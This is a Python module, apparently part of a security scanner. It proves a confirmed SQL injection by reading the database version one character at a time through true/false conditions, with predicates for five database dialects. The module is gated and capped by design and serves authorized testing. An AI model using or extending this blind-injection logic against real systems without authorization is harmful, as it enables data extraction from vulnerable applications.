"""Proof of impact: one harmless fact that shows what a weakness lets through.

A finding that says "a condition written into the value is evaluated by the
database" is true and, to the person who must fund the fix, abstract. A
tester shows it: *this is your database's version, and I read it through the
search box.* One fact, harmless by itself, that could only have come from
inside.

That is what is here, and nothing else is:

  - **SQL injection**: the database's own name for its version — one value,
    the first :data:`MAX_CHARS` characters of it. It is read through the
    condition the finding already proved: "is character 3 above 'm'?", true
    or false, a character at a time. No table is named, no row is read, no
    second value is asked for.

Command injection, path traversal and the upload class already prove
themselves with a number that was never sent or one line of a file every
user may read: there is nothing to add to them.

It is off unless a person switched it on for the project (*Proof of
impact*), and it needs both keys like everything that sends an attack value.
A run reads at most :data:`MAX_PROOFS_PER_RUN` such facts: one is the proof,
a dozen would be a survey.

What is asked is fixed here, in code. It is not a value anybody can add
(app/scanning/attack_values.py holds none of it), a definition package
cannot carry it, and a model cannot write it.
"""

from __future__ import annotations

from collections.abc import Callable
from dataclasses import dataclass
from typing import Any

# How much of the value is read, and what each character costs: a search by
# halves over printable ASCII.
MAX_CHARS = 32
_LOW, _HIGH = 32, 126
REQUESTS_PER_CHAR = 7
# Facts one run reads.
MAX_PROOFS_PER_RUN = 2
# The most one fact costs: that the condition can be asked a question at all
# (two), which database it is (one each), how long the value is, its
# characters, and the first one once more.
MAX_LENGTH = 80


@dataclass(frozen=True)
class _Dialect:
    name: str
    version: str  # the expression that is the version
    length: str  # its length, of {x}
    code: str  # the character code of the {i}-th character of {x}


DIALECTS: tuple[_Dialect, ...] = (
    _Dialect("MySQL", "@@version", "CHAR_LENGTH({x})", "ASCII(SUBSTRING({x},{i},1))"),
    _Dialect("PostgreSQL", "version()", "LENGTH({x})", "ASCII(SUBSTRING({x},{i},1))"),
    _Dialect("SQL Server", "@@version", "LEN({x})", "ASCII(SUBSTRING({x},{i},1))"),
    _Dialect("SQLite", "sqlite_version()", "LENGTH({x})", "UNICODE(SUBSTR({x},{i},1))"),
    _Dialect(
        "Oracle",
        "(SELECT banner FROM v$version WHERE ROWNUM=1)",
        "LENGTH({x})",
        "ASCII(SUBSTR({x},{i},1))",
    ),
)
REQUESTS = 2 + len(DIALECTS) + 7 + MAX_CHARS * REQUESTS_PER_CHAR + 1


@dataclass(frozen=True)
class Read:
    """What was read: which database answered to its own functions, and the
    beginning of what it says its version is."""

    database: str
    value: str
    whole: bool  # False: the value is longer than what was read
    requests: int

    def says(self) -> str:
        more = "" if self.whole else f" (its first {len(self.value)} characters)"
        return f"{self.database} says its version is {self.value!r}{more}"


def question(true_tail: str) -> Callable[[str], str] | None:
    """How a question is put through a condition the page follows: what is
    written after the value so that the page is as it is when ``predicate``
    is true and another when it is false. None for a condition this cannot
    be read out of."""
    head, joined, rest = true_tail.partition(" AND ")
    if not joined or not rest:
        return None
    try:
        rest = rest.format(n=1, m=1)
    except (KeyError, IndexError, ValueError):
        return None
    return lambda predicate: f"{head} AND ({predicate}) AND {rest}"


def sql_version(ask: Callable[[str], bool | None], named: str = "") -> Read | None:
    """The database's version, read through ``ask`` — which puts a predicate
    to the database and says whether it held (None: the question could not
    be put). ``named``: the database an error named, tried first.

    None where the condition does not answer questions after all (true is
    not told from false), where no database answers to its own functions, or
    where an answer stops making sense part of the way: half a version is no
    proof."""
    asked = 0

    def held(predicate: str) -> bool | None:
        nonlocal asked
        asked += 1
        return ask(predicate)

    if held("1=1") is not True or held("1=2") is not False:
        return None
    order = sorted(DIALECTS, key=lambda d: d.name != named)
    dialect = next((d for d in order if held(d.length.format(x=d.version) + ">0") is True), None)
    if dialect is None:
        return None
    x = dialect.version
    length = _search(lambda n: held(f"{dialect.length.format(x=x)}>{n}"), 0, MAX_LENGTH)
    if length is None or length < 1:
        return None
    read: list[str] = []
    for i in range(1, min(length, MAX_CHARS) + 1):
        code = dialect.code.format(x=x, i=i)

        def above(n: int, code: str = code) -> bool | None:
            return held(f"{code}>{n}")

        found = _search(above, _LOW - 1, _HIGH)
        if found is None or not _LOW <= found <= _HIGH:
            return None
        read.append(chr(found))
    first = dialect.code.format(x=x, i=1)
    if held(f"{first}={ord(read[0])}") is not True:
        return None  # asked once more, the answer was another: not a proof
    return Read(dialect.name, "".join(read), length <= MAX_CHARS, asked)


def _search(above: Callable[[int], Any], low: int, high: int) -> int | None:
    """The smallest n in (low, high] for which "the value is above n" is
    false — the value itself — by halves. None where a question went
    unanswered."""
    while low < high:
        middle = (low + high) // 2
        answer = above(middle)
        if answer is None:
            return None
        if answer:
            low = middle + 1
        else:
            high = middle
    return low
